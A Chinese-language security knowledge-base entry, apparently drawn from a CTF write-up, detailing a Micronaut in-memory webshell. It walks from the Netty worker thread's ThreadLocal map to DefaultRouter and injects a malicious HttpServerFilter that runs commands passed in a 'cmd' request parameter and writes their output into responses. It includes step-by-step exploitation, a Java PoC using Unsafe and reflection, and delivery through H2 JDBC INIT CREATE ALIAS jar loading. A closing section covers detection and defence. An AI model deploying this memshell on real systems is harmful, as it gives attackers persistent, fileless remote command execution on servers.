---
id: web-java-framework-micronaut-filter-memshell-alwaysmatcheshttpfilters
title: Micronaut Filter 内存马：Netty 线程 ThreadLocal 反查 RouteExecutor，向 DefaultRouter.alwaysMatchesHttpFilters 注入 HttpServerFilter
type: scenario
domain: web
path: web/java/framework
technique: micronaut-filter-memshell-alwaysmatcheshttpfilters
tags:
- java
- micronaut
- memshell
- filter
- netty
- threadlocal
- reflection
- router
- rce
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1046
  verified_at: '2026-12-10T16:38:49+08:00'
  notes: 已对照原文ez_micronaut节核对：Netty线程threadLocalMap/indexedVariables到DefaultRouter.alwaysMatchesHttpFilters注入AroundLegacyFilter的反射链与原文内存马代码一致；版本未标注故未设affected_versions；未复跑
url: /docs/web/java/framework/web-java-framework-micronaut-filter-memshell-alwaysmatcheshttpfilters/
draft: false
kb_aliases:
- Micronaut 内存马
- Micronaut Filter 内存马
- alwaysMatchesHttpFilters 注入
- AroundLegacyFilter
- PropagatedContextImpl 反查 NettyHttpRequest
- InternalThreadLocalMap indexedVariables
---

## 一句话结论

在基于 Netty 的 Micronaut 应用里，已获得任意类加载/执行能力后，可以从当前 Netty 工作线程的 `InternalThreadLocalMap.indexedVariables` 中找到 `PropagatedContextImpl`，沿 `ServerHttpRequestContext.httpRequest → NettyHttpRequest.channelHandlerContext → handler.requestHandler.routeExecutor → DefaultRouter` 逐层反射拿到路由器，把包装成 `AroundLegacyFilter` 的恶意 `HttpServerFilter` 追加进 `DefaultRouter.alwaysMatchesHttpFilters` 并用 `SupplierUtil.memoized(...)` 替换该字段，即可完成运行时 Filter 注册；之后任意带 `cmd` 参数的请求都会执行命令并把输出写回响应体。

## 原理

- **请求上下文的存放位置**：Micronaut 4 用 `PropagatedContext` 在请求线程上传播上下文元素。Netty 的连接工作线程是 `NonBlockingFastThreadLocalThread`（继承 Netty `FastThreadLocalThread`），其父类的 `threadLocalMap` 字段是 `InternalThreadLocalMap`，`indexedVariables` 数组里保存当前请求的 `PropagatedContextImpl` 等线程局部变量。
- **对象图逐层可达**：`PropagatedContextImpl.elements` 是 `PropagatedContextElement[]`，其中 `ServerHttpRequestContext` 持有本次请求的 `httpRequest`（`NettyHttpRequest`）；`NettyHttpRequest.channelHandlerContext` 是 Netty pipeline 上下文，其 `handler` 字段是 Micronaut 请求处理器，`handler.requestHandler.routeExecutor` 是 `RouteExecutor`，`routeExecutor.router` 是 `DefaultRouter`。
- **过滤器注册表**：`DefaultRouter.alwaysMatchesHttpFilters` 是 `Supplier<ArrayList<GenericHttpFilter>>`，保存对所有路由都生效的过滤器集合。拿到该 Supplier 后调用 `get()` 取得底层 ArrayList，追加新的 `GenericHttpFilter`，再用 `SupplierUtil.memoized(() -> filters)` 包一层并通过 `Unsafe.putObject` 写回字段，后续所有请求都会经过新过滤器。
- **适配器与顺序**：`io.micronaut.http.filter.AroundLegacyFilter` 是 Micronaut 内部把旧式 `HttpFilter` 适配成 `GenericHttpFilter` 的包装类，构造器为 `(HttpFilter, FilterOrder)`；用 `new FilterOrder.Dynamic(0)` 让恶意过滤器以最高优先级执行。直接使用框架的适配类可以避免自己实现 `GenericHttpFilter` 接口的版本差异。
- **命令执行与回显**：恶意 `HttpServerFilter.doFilter(request, chain)` 读取 `request.getParameters().get("cmd")`，按操作系统用 `Runtime.exec` 执行，并在 `Flux.from(chain.proceed(request)).doOnNext(response -> response.body(output))` 中把命令输出写入响应体，实现带外置参数的命令回显内存马。
- **为什么成立**：Micronaut 的路由/过滤器表是运行时可变的对象图，框架本身支持动态注册；只要能在请求线程内执行代码并反射访问内部字段，就能把恶意过滤器插入与业务过滤器同等信任的位置，且不落盘、重启即消失。
- **版本边界**：字段名（`threadLocalMap`/`indexedVariables`/`elements`/`alwaysMatchesHttpFilters`）与线程类型依赖 Micronaut 4.x 上下文传播与 Netty 实现（原文未标注具体版本）；不同小版本或非 Netty 运行时需要按对象图重新逐层确认。

## 触发条件

- 目标为基于 Netty 的 Micronaut 应用（原文环境，未标注具体版本）。
- 已有任意类加载/代码执行入口（如 H2 JDBC INIT 加载 jar/class、反序列化、表达式注入），且触发发生在处理 HTTP 请求的调用栈内，使当前线程持有 `PropagatedContextImpl`。
- 当前线程为 Netty 的 `NonBlockingFastThreadLocalThread`，且可反射访问 Netty/Micronaut 内部字段（JDK8 或开放相应 add-opens）。
- 目标未对运行时 Filter 注册做监控/白名单，重启不会在注册后立即发生。

## 利用步骤

1. 编写实现 `io.micronaut.http.filter.HttpServerFilter` 的恶意类，其入口方法（静态块或普通方法）执行注册逻辑；`doFilter` 中实现 `cmd` 参数命令执行与响应体回显。
2. 反射取 `Unsafe.theUnsafe`；取当前线程，若类名包含 `NettyThreadFactory$NonBlockingFastThreadLocalThread`，用 `objectFieldOffset` 读取父类字段 `threadLocalMap` 得到 `InternalThreadLocalMap`。
3. 反射取 `InternalThreadLocalMap.indexedVariables` 数组，遍历找到 `PropagatedContextImpl`，取 `elements` 中的 `ServerHttpRequestContext`，依次取 `httpRequest → channelHandlerContext → handler → requestHandler → routeExecutor → router`（`DefaultRouter`）。
4. 反射取 `alwaysMatchesHttpFilters` 的 Supplier 与其字段偏移，`get()` 出 ArrayList，追加 `new AroundLegacyFilter(evilFilter, new FilterOrder.Dynamic(0))`（构造器可 `setAccessible(true)` 后反射实例化）。
5. `Unsafe.putObject(router, offset, SupplierUtil.memoized(() -> filters))` 写回；注册完成。
6. 通过既有类加载入口加载该类并调用注册方法。原文的投递方式是 Micronaut 题目的「任意类实例化」原语 + hutool `PooledDataSource`/`DbConfig` 构造 H2 URL：`INIT=CREATE ALIAS LOAD_JAR AS 'void loadJar(...){URLClassLoader...}'` 加载本地 jar/class 并反射调用方法；不出网时先用 `BASE64_TO_JAR` 别名把 Base64 jar 落盘再加载。
7. 发送 `GET /?cmd=<命令>`，从响应体读取命令输出。

## PoC

注册骨架（按原文代码最小化，省略逐层字段名重复的反射细节）：

```java
public class EvilFilter {
    public void hacked() throws Exception {
        Field f = Unsafe.class.getDeclaredField("theUnsafe");
        f.setAccessible(true);
        Unsafe unsafe = (Unsafe) f.get(null);

        Thread current = Thread.currentThread();   // Netty 工作线程
        Field tlm = current.getClass().getSuperclass().getDeclaredField("threadLocalMap");
        InternalThreadLocalMap map = (InternalThreadLocalMap) unsafe.getObject(current,
                unsafe.objectFieldOffset(tlm));
        Field ivf = InternalThreadLocalMap.class.getDeclaredField("indexedVariables");
        ivf.setAccessible(true);
        Object[] vars = (Object[]) ivf.get(map);
        // 遍历 vars 找到 PropagatedContextImpl -> elements -> ServerHttpRequestContext
        // -> httpRequest(NettyHttpRequest) -> channelHandlerContext -> handler
        // -> requestHandler -> routeExecutor -> router(DefaultRouter)

        Field aff = DefaultRouter.class.getDeclaredField("alwaysMatchesHttpFilters");
        aff.setAccessible(true);
        Supplier<ArrayList<GenericHttpFilter>> supplier =
                (Supplier<ArrayList<GenericHttpFilter>>) unsafe.getObject(router,
                        unsafe.objectFieldOffset(aff));
        ArrayList<GenericHttpFilter> filters = supplier.get();

        HttpServerFilter evil = new HttpServerFilter() {
            @Override
            public Publisher<MutableHttpResponse<?>> doFilter(HttpRequest<?> request, ServerFilterChain chain) {
                String cmd = request.getParameters().get("cmd");
                String out = exec(cmd);   // Runtime.exec + Scanner 读输出
                return Flux.from(chain.proceed(request))
                        .doOnNext(r -> r.body(out));
            }
        };
        Class<?> alc = Class.forName("io.micronaut.http.filter.AroundLegacyFilter");
        Object around = alc.getDeclaredConstructor(HttpFilter.class, FilterOrder.class)
                .newInstance(evil, new FilterOrder.Dynamic(0));
        filters.add((GenericHttpFilter) around);
        unsafe.putObject(router, unsafe.objectFieldOffset(aff), SupplierUtil.memoized(() -> filters));
    }
}
```

原文未在托管环境复跑该内存马（题目为不出网 CTF 环境），字段层级需按目标版本核对。

## 变体与关联

- 同模式「框架注册表内存马」：Solon Filter（`ChainManager.addFilter`）见 [[web-java-framework-solon-filter-memshell-chainmanager-reflect]]；Blade Route 见 [[web-java-framework-blade-route-memshell]]；JFinal ActionMapping 见 [[web-java-framework-jfinal-actionmapping-route-memshell]]；Tomcat Filter 见 [[web-java-component-tomcat-dynamic-filter-memshell]]。
- 变体：不注册 Filter 而改 `DefaultRouter` 路由表/`RouteExecutor`，效果等价；`AroundLegacyFilter` 不可用时自行实现 `GenericHttpFilter`，或直接反射修改 `RequestHandler`。
- 投递变体：H2 JDBC URL `INIT` 的 `CREATE ALIAS LOAD_JAR`（本地/远程 jar、class 目录）与 `BASE64_TO_JAR`（不出网落盘）均可作为类加载载体，见 [[web-java-component-h2-init-single-statement-trace-stacked-alias-groovy]]、[[web-java-deser-hutool-pooleddsfactory-getdatasource-h2-runscript]]。
- 边界：触发线程非 Netty 工作线程、`PropagatedContextImpl` 不在 ThreadLocal（如异步线程池切换）、字段改名、强封装阻止 Unsafe/反射、应用重启时内存马失效。

## 检测与防御

- 检测：运行期 `DefaultRouter.alwaysMatchesHttpFilters` 内出现来源不明/运行时新增的 Filter；内存中出现含 `PropagatedContextImpl`、`alwaysMatchesHttpFilters`、`AroundLegacyFilter`、`Runtime.exec` 的类；带 `cmd` 参数的请求出现异常命令输出或子进程；可用内存马扫描工具枚举 Filter/Router 对象图。
- 防御：反序列化/表达式/类加载入口全部白名单化，禁止不可信数据触发任意类加载；H2 等内嵌数据库禁用 `INIT`/`CREATE ALIAS`；升级 Micronaut/Netty 并使用强封装（JDK17+ 不随意 add-opens），提高内部字段依赖的脆弱性；部署 RASP 与运行时完整性检测。
